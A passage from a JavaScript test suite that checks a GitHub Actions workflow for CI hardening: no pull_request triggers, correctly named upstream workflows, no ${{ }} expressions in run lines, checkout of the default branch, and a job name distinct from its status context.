  it('runs on main\'s files only: workflow_run, schedule and dispatch, never a pull_request trigger', () => {
    expect(code).toMatch(/^ {2}workflow_run:/m)
    expect(code).toMatch(/^ {2}schedule:/m)
    expect(code).not.toMatch(/^ {2}pull_request(_target)?:/m)
  })

  it('names workflows that exist, so a rename on main does not silently retire the fast path', () => {
    const named = code.match(/workflows: \[(.+)\]/)[1].split(',').map((s) => s.trim())
    const actual = ['ci.yml', 'docker-publish.yml'].map((f) => readFileSync(join(ROOT, '.github/workflows', f), 'utf8').match(/^name: (.+)$/m)[1].trim())
    expect(named).toEqual(actual)
  })

  it('passes event data through env, not through ${{ }} in a run line', () => {
    const runLines = code.split('\n').filter((l) => /^\s+(- )?run: /.test(l))
    expect(runLines.length).toBeGreaterThan(0)
    for (const l of runLines) expect(l).not.toContain('${{')
  })

  it('checks out the default branch even when dispatched from another one', () => {
    expect(code).toMatch(/ref: \$\{\{ github\.event\.repository\.default_branch \|\| 'main' \}\}/)
  })

  it('does not name its job after the status, which the script treats as an impostor', () => {
    expect(code).toMatch(/^ {4}name: /m)
    expect(code).not.toMatch(new RegExp(`^ {4}name: ${CONTEXT}$`, 'm'))
  })
})
